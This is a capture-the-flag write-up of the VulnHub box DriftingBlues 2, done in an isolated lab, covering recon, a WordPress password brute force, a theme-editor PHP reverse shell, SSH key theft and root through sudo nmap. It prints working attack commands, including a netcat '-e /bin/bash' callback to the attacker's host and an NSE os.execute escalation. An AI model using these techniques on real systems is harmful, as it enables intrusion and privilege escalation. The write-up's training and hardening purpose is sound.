# DriftingBlues 2 — VulnHub

| Field | Value |
|-------|-------|
| Platform | VulnHub |
| Difficulty | Easy |
| OS | Linux (Debian 10) |
| Target IP | 192.168.56.42 |
| Date | 2026-12-30 |
| Tags | Anonymous FTP, Steganography, WordPress Hacking, Theme reverse shell, Lateral movement, GTFOBins, Privilege escalation |

## Summary

DriftingBlues 2 is a Debian 10 box that chains a few web and misconfiguration flaws. Anonymous FTP leaked a `secret.jpg` that turned out to be a steganography dead end, so the real way in was port 80: a hidden WordPress blog whose only author, `albert`, had a rockyou-crackable password that `wpscan` recovered. The media uploader rejected PHP, but the Theme Editor did not, so a theme-based reverse shell returned a `www-data` shell. From there a world-readable `id_rsa` in `freddie`'s home gave lateral movement over SSH, and a `NOPASSWD` `sudo nmap` escalated to root through the scripting engine.

This was a graybox exercise: I already knew the network the target sat on, so recon started from host discovery rather than OSINT.

## Setup

I converted the OVA to qcow2 because I run KVM/QEMU and qcow2 is the format it prefers. The disk imported as a VirtIO disk and, unlike earlier boxes, this one booted straight to a login prompt on VirtIO with no disk-bus change needed.

![The DriftingBlues 2 boot and login prompt (Debian 10)](<images/Pasted image 20261230033118.png>)

![The VM disk imported as qcow2 on a VirtIO bus](<images/Pasted image 20261230033533.png>)

I attached the target to the same isolated `ctf-lab` network as my Kali box, which is what makes this a graybox: both machines sit on one private network so they can talk to each other, nothing else.

![The target's NIC on the isolated ctf-lab network](<images/Pasted image 20261230084130.png>)

Then the headache. A ping sweep of the network only ever returned two hosts, the gateway and my Kali box. The target simply would not appear.

![nmap -sn finds only two hosts: the target is missing](<images/Pasted image 20261230084645.png>)

I spent several hours on this. I tried two interfaces with different device models, rebuilt the isolated network, rebooted, and switched the NIC model from `virtio` to `e1000e`, and none of it worked.

![Switching the NIC model to e1000e, still no target on the network](<images/Pasted image 20261230085640.png>)

The box was up but had no IP, and with no access I could not see why from the outside. The fix came from booting the VM into a root shell through GRUB and looking from the inside. `ip link` showed the real interfaces the kernel had created, `ens1` and `enp8s0`, both `DOWN`.

![From a GRUB root shell, ip link shows ens1 and enp8s0, both down](<images/Pasted image 20261230153651.png>)

`/etc/network/interfaces` explained it: the box was configured to bring up an interface named `enp0s3`, which does not exist under my hypervisor. Nothing matched the real NIC names, so no interface ever came up or asked for DHCP.

![/etc/network/interfaces expects enp0s3, which does not exist here](<images/Pasted image 20261230153801.png>)

I edited the file to match the interfaces the box actually had, `ens1` and `enp8s0`, and set them to DHCP.

![The interfaces file edited to use ens1 and enp8s0](<images/Pasted image 20261230154448.png>)

## 1. Reconnaissance

With the interface fixed, the ping sweep finally saw the target at **192.168.56.42**.

```bash
nmap -sn 192.168.56.0/24
```

![Ping sweep now shows the target at .42](<images/Pasted image 20261230155512.png>)

I scanned in two terminals at once: a full TCP scan of every port, and a UDP scan of the common ports (UDP is slow, so scanning all 65,535 would take an eternity). For the detail behind these flags, see the Nmap section in `docs/pentesting/penetration-testing.md`.

```bash
nmap -sS -p- 192.168.56.42 -oN full-tcp-scan.txt
nmap -sU -F 192.168.56.42 -oN udp-scan.txt
```

Three TCP ports were open: **21 (ftp)**, **22 (ssh)** and **80 (http)**. UDP had nothing.

![Full TCP scan: 21, 22 and 80 open](<images/Pasted image 20261230162130.png>)

![UDP scan: all ports in ignored states](<images/Pasted image 20261230162155.png>)

## 2. Enumeration

Focusing on the three open ports, I ran version and OS detection to learn the exact software.

```bash
nmap -p 21,22,80 -A -T3 192.168.56.42 -oN port-enumeration1.txt
```

This surfaced the first real leads: **ProFTPD** with **anonymous FTP login allowed** and a `secret.jpg` sitting in it, **OpenSSH 7.9p1 (Debian 10)**, and **Apache 2.4.38 (Debian)** serving a page with no title.

![Service detection: anonymous FTP with secret.jpg, OpenSSH 7.9, Apache 2.4.38](<images/Pasted image 20261230163545.png>)

### The FTP branch (and a steganography dead end)

Anonymous FTP is worth a word, since it is the first time it shows up here. FTP normally wants a username and password, but a server can be set to accept the literal user `anonymous` (or `ftp`) with any password, usually an email address or nothing at all. It was meant for public file distribution. It becomes a finding the moment it exposes files that were never meant to be public, which is exactly what happens here: the server grants access and lists `secret.jpg`.

```bash
ftp 192.168.56.42
# Name: anonymous   Password: (empty)
ls
```

![Anonymous FTP login succeeds and lists secret.jpg](<images/Pasted image 20261230165636.png>)

One habit matters when pulling files over FTP. FTP has two transfer modes: `ascii` for text and `binary` for everything else. In `ascii` mode the server rewrites line endings, which quietly corrupts non-text files like images, archives and executables. `secret.jpg` is an image, so I switched to `binary` before the `get`, otherwise I would have downloaded a broken file.

```bash
binary
get secret.jpg
```

![Switching to binary mode and downloading secret.jpg](<images/Pasted image 20261230170340.png>)

![secret.jpg now sits on Kali alongside the scan output](<images/Pasted image 20261230170408.png>)

A file named `secret.jpg` invites a look at its metadata and contents. `exiftool` showed only that it was made in Adobe Photoshop Elements, nothing useful, and `strings` was worse, just noise.

```bash
exiftool secret.jpg
strings secret.jpg
```

![exiftool metadata: nothing useful](<images/Pasted image 20261230171241.png>)

![strings on the image: only noise](<images/Pasted image 20261230171335.png>)

Opened in a browser it is just a photo of a blues musician, nothing hidden in plain sight.

![secret.jpg is a photo of a blues guitarist](<images/Pasted image 20261230175511.png>)

That points at steganography, the practice of hiding data inside an innocent-looking file such as an image or audio clip. The common tool for JPEGs is `steghide`, which embeds encrypted data and needs a passphrase to pull it back out.

![What steghide is and the commands it uses](<images/Pasted image 20261230180117.png>)

And that is where this branch stops: `steghide extract` asks for a passphrase I do not have, and nothing so far has handed me one.

![steghide extract asks for a passphrase I do not have](<images/Pasted image 20261230180815.png>)

> A passphrase-protected file and no passphrase anywhere in sight: is this really the way in, or is it bait to burn hours on? I parked `secret.jpg` here rather than grind at it, and moved to the other open service. Knowing when to drop a thread is a skill of its own.

### The web branch (port 80)

The alternative was port 80. The page itself is almost empty, just a tiled "NO MUTANTS ALLOWED" background.

![The web page: a tiled NO MUTANTS ALLOWED banner](<images/Pasted image 20261230181441.png>)

The source had nothing either, only a body with a background image.

![Page source: just a background image, no hints](<images/Pasted image 20261230181546.png>)

So I ran nikto for a broader sweep. The useful line was the last one: a **WordPress login found at `/blog/wp-login.php`**.

```bash
nikto -h http://192.168.56.42
```

![nikto flags a WordPress login at /blog/wp-login.php](<images/Pasted image 20261230182100.png>)

Directory brute forcing with gobuster confirmed the `/blog` path.

```bash
gobuster dir -u http://192.168.56.42 -w /usr/share/wordlists/dirb/common.txt
```

![gobuster finds /blog](<images/Pasted image 20261230183020.png>)

`/blog` is a small WordPress site, the "drifting blues tech blog", with a handful of posts.

![The /blog WordPress site with its posts](<images/Pasted image 20261230183324.png>)

The posts and comments are the interesting part: comments carry names, but what I wanted was a real WordPress user, so the author of a post is the better lead.

![Recent posts and comments on the blog](<images/Pasted image 20261230193336.png>)

Clicking through a post broke, though: the links point at the hostname `driftingblues.box`, which my machine cannot resolve because I am browsing by IP.

![The browser cannot resolve driftingblues.box](<images/Pasted image 20261230193557.png>)

The fix is a local name resolution entry: map the hostname to the target IP in `/etc/hosts`.

```bash
echo "192.168.56.42 driftingblues.box" | sudo tee -a /etc/hosts
```

![Adding driftingblues.box to /etc/hosts](<images/Pasted image 20261230194635.png>)

With that, the post opens, and it names its author: **albert**. That is a confirmed WordPress user.

![The post opens and shows it was written by albert](<images/Pasted image 20261230194723.png>)

To enumerate WordPress properly I used `wpscan`, a scanner built for it: it fingerprints the version, lists users, themes and plugins, and can brute force logins.

![wpscan, the WordPress security scanner](<images/Pasted image 20261230195727.png>)

```bash
wpscan --url http://192.168.56.42/blog/
```

![wpscan running against the blog](<images/Pasted image 20261230195946.png>)

It flagged directory listing enabled on the uploads folder (empty, as it turned out) and, more usefully, pinned the version.

![wpscan: uploads directory listing enabled](<images/Pasted image 20261230200654.png>)

![The uploads directory is empty](<images/Pasted image 20261230200915.png>)

**WordPress 5.6**, released December 2020 and already insecure.

![wpscan identifies WordPress 5.6](<images/Pasted image 20261230201013.png>)

## 3. Vulnerability assessment

Knowing the exact version, I searched for a usable exploit. Exploit-DB and the wpscan vulnerability list had plenty for WordPress 5.6, but nothing clean and unauthenticated that fit, so I noted them and chose a more direct route: I already had a valid user, so I would brute force the login.

![The WordPress 5.6 vulnerability list, noted for later](<images/Pasted image 20261230202106.png>)

First I needed the login page, so another gobuster, this time against `/blog/`, found the standard `wp-admin`.

```bash
gobuster dir -u http://192.168.56.42/blog/ -w /usr/share/wordlists/dirb/common.txt
```

![gobuster on /blog/ reveals wp-admin](<images/Pasted image 20261230202415.png>)

![The WordPress wp-admin login page](<images/Pasted image 20261230202525.png>)

## 4. Exploitation

`wpscan` can brute force a known user through the login, so I pointed it at `albert` with rockyou.

```bash
wpscan --url http://192.168.56.42/blog/ -P /usr/share/wordlists/rockyou.txt -U albert
```

![wpscan starting a password brute force against albert](<images/Pasted image 20261230202923.png>)

It found the password: **`albert:scotland1`**.

![wpscan recovers albert's password: scotland1](<images/Pasted image 20261230203139.png>)

Those credentials logged straight into the admin panel.

![Logging into wp-admin as albert](<images/Pasted image 20261231002505.png>)

![The WordPress dashboard, logged in as albert](<images/Pasted image 20261231002535.png>)

From an admin session the goal is code execution. The first idea, reusing the same pentestmonkey PHP reverse shell from the previous box, was to drop it through the Media Library, which accepts uploads up to 2 MB.

![The WordPress Media Library upload area](<images/Pasted image 20261231013604.png>)

I set the shell's callback to my Kali IP and a listener port, the same values as before.

![Editing the reverse shell's IP and port](<images/Pasted image 20261231014005.png>)

But the media uploader rejected it: "this file type is not permitted for security reasons." WordPress filters uploads by extension, and `.php` is not on the list.

![The media upload is blocked by file-type filtering](<images/Pasted image 20261231014302.png>)

When one WordPress upload path is filtered, the admin panel usually offers another. There are two classic routes to code execution from `wp-admin`:

- **Theme-based reverse shell:** edit a PHP file in an installed theme through Appearance to Theme Editor (a `header.php` or `404.php`, for example). The code runs when the web server renders that template, which you trigger by requesting the page.
- **Plugin-based reverse shell:** wrap PHP in standard plugin headers inside a ZIP, upload it under Plugins to Add New to Upload Plugin, and activate it so WordPress loads the code. One gotcha in labs: a synchronous shell can stall the activation request until the connection closes.

Which to use is a question of what is available. The media upload was blocked, but the Theme Editor was not and the theme file was writable, so the theme route was the direct one here. The plugin route is the fallback when the Theme Editor is disabled (for example `DISALLOW_FILE_EDIT`) or when only plugin upload is allowed.

I went with the theme-based shell. I opened a netcat listener on 9292, then pasted the PHP reverse shell into the active theme's `header.php` (the header is a good choice because it is among the first things executed when a page loads).

![Pasting the reverse shell into the Twenty Twenty-One header.php via the Theme Editor](<images/Pasted image 20261231021431.png>)

Updating the file and loading the site triggered it. The listener caught a shell as **`www-data`** on Debian 10, kernel 4.19.

```bash
nc -nlvp 9292
```

![The reverse shell connects back as www-data](<images/Pasted image 20261231021645.png>)

## 5. Post-exploitation

A theme-editor shell is fragile: if the file is overwritten or the request ends, the shell dies. So before doing anything else I built a second, independent connection as a backup. From the first shell I dialed back out to a second listener on 9393.

```bash
# on Kali
nc -nlvp 9393
# in the www-data shell
nc 192.168.56.10 9393 -e /bin/bash
```

![Opening a second listener on 9393 as a backup](<images/Pasted image 20261231023030.png>)

![Connecting back out to the backup listener](<images/Pasted image 20261231023055.png>)

With a stable foothold I enumerated. `uname -a` confirmed the 4.19 kernel, and `sudo -l` wanted a password `www-data` does not have, so sudo was a dead end for this account.

![uname and a failed sudo -l as www-data](<images/Pasted image 20261231024316.png>)

`/etc/passwd` showed the account that mattered: besides root, **`freddie`** has a real `/bin/bash` login shell. That makes freddie the target for lateral movement, the step of moving sideways to another user before trying to move up.

![/etc/passwd reveals the user freddie with a bash shell](<images/Pasted image 20261231025341.png>)

In freddie's home there is a `user.txt` I cannot read as `www-data`.

![freddie's user.txt is there but not readable as www-data](<images/Pasted image 20261231031106.png>)

Listing with `-la` exposed the hidden `.ssh` directory, which I could read, and inside it the prize: an `id_rsa`, a private SSH key.

![freddie's .ssh directory holds id_rsa, id_rsa.pub and authorized_keys](<images/Pasted image 20261231031636.png>)

A readable private key is a serious leak. SSH key authentication lets you log in as the key's owner without their password, so this `id_rsa` is effectively freddie's account. I copied it to my machine.

![Reading freddie's private key](<images/Pasted image 20261231031933.png>)

SSH refused the key at first: "UNPROTECTED PRIVATE KEY FILE", because the file was world-readable (0664). SSH ignores a private key that other users could read, as a safety check.

![SSH rejects the key because its permissions are too open](<images/Pasted image 20261231062525.png>)

The fix is to restrict it to the owner only.

```bash
chmod 400 freddie-ssh-private-key
```

![chmod 400 tightens the key to owner-only](<images/Pasted image 20261231063412.png>)

With the permissions fixed, the key logged me in as freddie.

```bash
ssh -i freddie-ssh-private-key freddie@192.168.56.42
```

![Logged in over SSH as freddie](<images/Pasted image 20261231063504.png>)

And the first flag, `user.txt`, was now readable.

![The first flag (user.txt), flag 1/2](<images/Pasted image 20261231063918.png>)

### Privilege escalation

The second flag lives in root's home, so I needed to go from freddie to root. The first thing to check for a user with a shell is what they can run as root. `sudo -l` showed freddie can run `nmap` as root with no password.

```bash
sudo -l
```

![freddie can run nmap as root with NOPASSWD](<images/Pasted image 20261231064345.png>)

A privileged binary is a privilege-escalation lead whenever it can be made to run a shell or arbitrary code. GTFOBins is the reference for exactly this. Its nmap entry has an interactive-mode shell escape, but with a version requirement.

![The GTFOBins nmap entry: interactive mode, versions 2.02 to 5.21](<images/Pasted image 20261231070027.png>)

The interactive trick only works on nmap 2.02 to 5.21, and this box runs nmap 7.70, so that path was out.

![nmap --version shows 7.70, too new for the interactive escape](<images/Pasted image 20261231070243.png>)

Modern nmap has no `--interactive`, but it still runs Lua through its scripting engine (NSE), and GTFOBins documents that path too: write a script that executes a shell, then run it through sudo.

![The GTFOBins NSE method for modern nmap](<images/Pasted image 20261231071354.png>)

So I wrote a one-line NSE script that spawns bash and ran it as root. The `sudo nmap` runs as root, the script fires `os.execute`, and the bash it opens inherits root. For the general theory see the privilege-escalation section in `docs/pentesting/penetration-testing.md`.

```bash
echo 'os.execute("/bin/bash")' > /tmp/root.nse
sudo nmap --script=/tmp/root.nse
```

![The NSE script runs through sudo nmap and drops a root shell](<images/Pasted image 20261231071935.png>)

`id` confirmed `uid=0(root)`, and the second flag was in `/root/root.txt`. Box done.

![uid=0 root, and the second flag (root.txt), flag 2/2](<images/Pasted image 20261231072355.png>)

## 6. Lessons

- **The multi-hour blocker was the lab, not the box.** The target never appeared on a ping sweep because its `/etc/network/interfaces` named `enp0s3`, while KVM gave it `ens1` and `enp8s0`, so no interface ever came up. The habit to carry forward: when a VulnHub machine refuses to show on `-sn`, boot it into a GRUB root shell and compare `ip link` against `/etc/network/interfaces` before touching the hypervisor again. Swapping the NIC model, which I wasted time on, was never going to fix a name mismatch inside the guest.
- **Knowing when to drop a thread.** `secret.jpg` over anonymous FTP looked like the way in, but `steghide` needed a passphrase that nothing on the box provided. A passphrase-protected file with no password source is usually a distraction. I parked it and the real path was the other open port, 80.
- **A blocked upload is rarely the end of the road.** The Media Library rejected `.php`, but the Theme Editor happily ran it. When one WordPress upload path is filtered, check the others (theme editor, plugin upload) before assuming the admin panel is a dead end. The choice between a theme-based and a plugin-based shell comes down to which editor or uploader the panel actually leaves open.
- **Tighten key permissions before using them.** The leaked `id_rsa` was useless until `chmod 400`; SSH silently refuses a key other users could read. Worth doing reflexively right after copying any key.
- **Check the tool version against the technique.** The classic `nmap --interactive` escape is dead on modern builds. Reading the GTFOBins version requirement first, then reaching for the `--script` NSE method for 7.70, saved me from chasing a trick that could not work here.
- **What hardening would have caught this:** anonymous FTP exposing a file, a rockyou-crackable WordPress password, a world-readable private SSH key, and a `NOPASSWD` `sudo nmap` were each the real weakness. Any one of them removed, strong passwords, `chmod 600` on keys, and no shell-capable binary in sudoers, breaks the chain. These tie back to the privilege-escalation material in `docs/pentesting/penetration-testing.md`.
